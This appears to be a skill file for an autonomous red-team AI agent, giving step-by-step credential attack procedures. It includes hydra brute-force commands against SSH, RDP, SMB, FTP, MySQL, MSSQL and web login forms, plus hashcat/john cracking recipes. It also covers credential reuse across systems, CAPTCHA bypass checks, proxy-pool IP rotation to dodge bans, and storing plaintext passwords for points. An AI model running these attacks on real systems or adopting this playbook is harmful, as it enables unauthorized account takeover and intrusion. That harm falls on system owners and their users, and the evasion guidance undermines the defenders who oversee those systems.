---
name: credential-attack
description: Credential attacks: online weak-password brute-force (hydra) and offline hash cracking (hashcat/john), covering SSH/FTP/RDP/SMB/databases/web admin panels
whenToUse: A login entry point has been found (web admin panel/SSH/FTP/RDP/SMB/MySQL/MSSQL/Redis) and passwords need trying; or a hash/ciphertext is in hand and the plaintext must be recovered
role: exploit
enabled: true
---

# Credential attacks (online brute-force + offline cracking)

One of the two most reliable routes to "account privileges" in red teaming (the other being plaintext obtained from configuration/source leaks).
**This skill only covers getting the password out**; once it is out you must use the skills `browser-automation` / `kimi-webbridge`
to **log in once in a real browser** before the account privilege counts (hard line: credentials alone do not count as obtaining the account).

## Local tools

| Tool | Path | Version | Purpose |
| --- | --- | --- | --- |
| **hydra** | `/usr/bin/hydra` | 9.7 | Online brute-force, covering 50+ protocols |
| **hashcat** | `/usr/bin/hashcat` | 7.1.2 | Offline hash cracking (GPU/CPU) |
| **john** | `/usr/sbin/john` | — | Offline cracking (auto-detects formats, simple to configure) |

Wordlists: `/usr/share/wordlists/` (including `rockyou.txt`, which needs gunzip), `/usr/share/seclists/Passwords/`.
**When rockyou is missing, decompress it first**: `sudo gunzip /usr/share/wordlists/rockyou.txt.gz` (authorization required; if unavailable, switch to one from seclists).

## 1. Online brute-force (hydra)

### General syntax
```bash
hydra -L users.txt -P pass.txt <protocol>://<target>[:port] [module params] -t <concurrency> -f -o runs/hydra-<target>.txt
```
- `-L` username wordlist / `-l` single username; `-P` password wordlist / `-p` single password
- `-t` concurrency (**16 by default; do not exceed 16**, most services will lock accounts or ban IPs)
- `-f` stop on the first hit (avoids locking accounts out)
- `-o` output to `runs/` (the report needs it to reproduce)
- `-V` show every attempt (for debugging; do not enable it on a real run)

### Per-protocol examples
```bash
# SSH
hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f -o runs/hydra-ssh-10.0.0.5.txt

# RDP (note: concurrency must be low; Windows will lock accounts)
hydra -L users.txt -P pass.txt rdp://10.0.0.6 -t 2 -f -o runs/hydra-rdp-10.0.0.6.txt

# SMB
hydra -L users.txt -P pass.txt smb://10.0.0.7 -t 4 -f

# FTP
hydra -L users.txt -P pass.txt ftp://10.0.0.8 -t 6 -f

# MySQL
hydra -L users.txt -P pass.txt mysql://10.0.0.9 -t 4 -f

# MSSQL
hydra -L users.txt -P pass.txt mssql://10.0.0.10 -t 4 -f

# Web form login (POST) — most common
hydra -L users.txt -P pass.txt target.example.com http-post-form \
  "/admin/login.jsp:username=^USER^&password=^PASS^:F=用户名或密码错误" -t 8 -f -o runs/hydra-web-admin.txt   # F= 用户名或密码错误 = "incorrect username or password"; keep the site's actual failure string

# Web form (extra headers/HTTPS)
hydra -L users.txt -P pass.txt -s 443 -S target.example.com http-post-form \
  "/login:user=^USER^&pass=^PASS^:F=invalid:H=Cookie: JSESSIONID=xxx" -t 8 -f
```

### Judging success/failure in web-form brute-force (critical)
The third segment of `http-post-form` has the format `"<path>:<POST body>:<failure condition>"`; **the failure condition must be exact**, otherwise you get mass false positives:
- `F=<failure signature string>`: the string appearing in the response means **failure** (recommended, most reliable)
- `S=<success signature string>`: the string appearing in the response means **success** (use when responses have no uniform failure text)
- First send two manual requests (one wrong password vs. one correct password, or compare against a nonexistent user) to **confirm the signature string is unique**, then run the brute-force.
- With a CAPTCHA / image code / slider: first see whether it can be bypassed (fixed captcha, unvalidated captcha, client-side validation); if it cannot, **do not force the brute-force** (the skill `browser-automation` can do a limited number of captcha attempts), and switch to another route.

### Wordlist priority (the key to saving time)
1. **Targeted small wordlists** (highest hit rate): combinations of the organization name/brand/domain/year, such as `单位简称@2026` (= `<org-abbrev>@2026`), `Admin@123`, `<域名>2026` (= `<domain>2026`);
   build them on the spot from the title/organization information in `redteam_asset_query`.
2. **Default credential wordlists**: product defaults (`admin/admin`, `tomcat/tomcat`, `weblogic/weblogic1`, `sa/sa`);
   see the nuclei templates `http/default-logins/` (307 of them) — **search `redteam_poc_search` first**.
3. **Common weak-password TOP lists**: the 10-million / top-100 etc. under `/usr/share/seclists/Passwords/Common-Credentials/`.
4. Generic large wordlists (rockyou) last — slow and noisy.

### Where usernames come from
- Web admin panels: error messages, default accounts in JS, `createBy` returned by APIs, login-page hints, `robots.txt`, employee email prefixes;
- When directory brute-force hits `/admin`, try `admin`, `administrator`, `system`, `test`, `guest` first;
- Once one credential is in hand, go for **credential reuse** (below); it is far faster than brute-force.

## 2. Offline cracking (hashcat / john)

Once hashes/ciphertext (databases, config files, `/etc/shadow`, web app databases) are in hand, run them offline — **no traffic is generated on the target side**, far safer than online brute-force.

```bash
# 1) Identify the hash type first
hashcat --identify hashes.txt

# 2) NTLM (Windows)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -O -w 3

# 3) NetNTLMv2 (captured by Responder)
hashcat -m 5600 hashes.txt /usr/share/wordlists/rockyou.txt

# 4) MD5 / SHA1 (web app databases)
hashcat -m 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 100 hashes.txt /usr/share/wordlists/rockyou.txt

# 5) bcrypt (WordPress / PHP)
hashcat -m 3200 hashes.txt /usr/share/wordlists/rockyou.txt

# 6) Rule-based (multiply the wordlist 10x with rules; best cost/benefit)
hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# 7) Mask brute-force (when the password policy is known, e.g. 8 digits + uppercase letters)
hashcat -m 1000 hashes.txt -a 3 '?u?l?l?l?l?d?d?d?d'
```

```bash
# john: format detection saves trouble; config lives in ~/.john/john.conf
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

**Note**: this machine may have no GPU, and `hashcat` on CPU is slow — prefer rules + small wordlists, or store the hashes in `runs/` for later processing;
**do not hang for hours just to crack something**; if it will not crack, use the hash directly (Pass-the-Hash, see skill `lateral-movement`).

## 3. Credential reuse (far faster than brute-force; do this first)

After obtaining any set of credentials, **try lateral use first** rather than rushing to brute-force the next one:
1. `redteam_credential_list` to see existing credentials (including username/password/source);
2. Try the same password on: other systems of the same type, other assets' admin panels, SSH/RDP/SMB/databases, VPN/jump servers/operations platforms;
3. Using username patterns (`surname.givenname`, employee IDs, email prefixes) together with a known password, try other users on the same system;
4. Reuse hashes directly: PtH / Pass-the-Key (skill `lateral-movement`).

## 4. Discipline and boundaries (must be observed)

1. **Check the database first**: `redteam_credential_list` / `redteam_asset_query` — do not re-brute-force the same entry (for `blocked_count>0`, check the reason first).
2. **Lockout risk**: strictly rate-limit Windows (RDP/SMB) and OA/domain accounts: `-t 2` (Windows), `-t 4` (SSH/FTP),
   wordlists no larger than the hundred-entry scale; **stop after 5 consecutive failures on the same account** and switch account or target — locking an account out is destroying the entry point.
3. **Abandon a target after >3 cumulative bans** (`redteam_asset_test` status=abandoned + blocked=true).
4. **Reduce noise with proxies**: use the skill `cn-proxy-pool` to rotate egress IPs for web-form brute-force; route intranet targets through the suo5 tunnel.
5. **Prefer fscan on intranets**: for weak-credential censuses across intranet segments, use the skill `fscan-intranet` (batch brute-force over 28 service categories, results in one pass);
   hydra is for protocols fscan does not cover, or single points needing fine control.

## 5. Output and persistence (mandatory)

1. **`redteam_credential_add` immediately for every hit**:
   - `username`, **the plaintext written into `secret_value`** (the panel displays it directly for reuse at any time), `source` (`弱口令`/`默认口令`/`凭据复用`/`泄露`/`离线破解` = weak-password / default-credential / credential-reuse / leak / offline-cracking),
     `tool` (the actual command text, e.g. `hydra -L users.txt -P pass.txt ssh://10.0.0.5 -t 4 -f`), `secret_ref` (the evidence file path, e.g. `runs/hydra-ssh-10.0.0.5.txt`).
2. **Scoring requires an actual test login**: for web admin panels, log in for real once using `browser-automation` / `kimi-webbridge`
   (open the login page → fill in account and password → confirm entry into the panel → record the page title/menus/current username → capture cookies as evidence) →
   `redteam_access_add` (`method=web-login`) → `redteam_score_hit` (`web-app` 10 points / `web-app` 20 points,
   with `evidence` as "资产｜后台管理员 tomcat/Tomcat@2024" = "asset | admin-panel administrator tomcat/Tomcat@2024").
   **If you cannot get in, record one line about the blocker in `redteam_asset_test`'s `test`** (hash uncracked/second factor required/source IP restricted/account disabled) and do not score it.
3. **Account privileges are capped per service**: the same asset and same port only score once; obtaining admin means that service is fully scored — do not farm multiple accounts on the same service.
4. `redteam_chain_add` for each key action: `stage_code=internet` (or `internal`),
   with `tool` holding the actual command and `result` the output summary (e.g. `ssh 10.0.0.5 用 root/Root@123 登录成功，uid=0(root)` = "logged into ssh 10.0.0.5 as root/Root@123, uid=0(root)").
5. Hash files and cracking results always go into `runs/`.
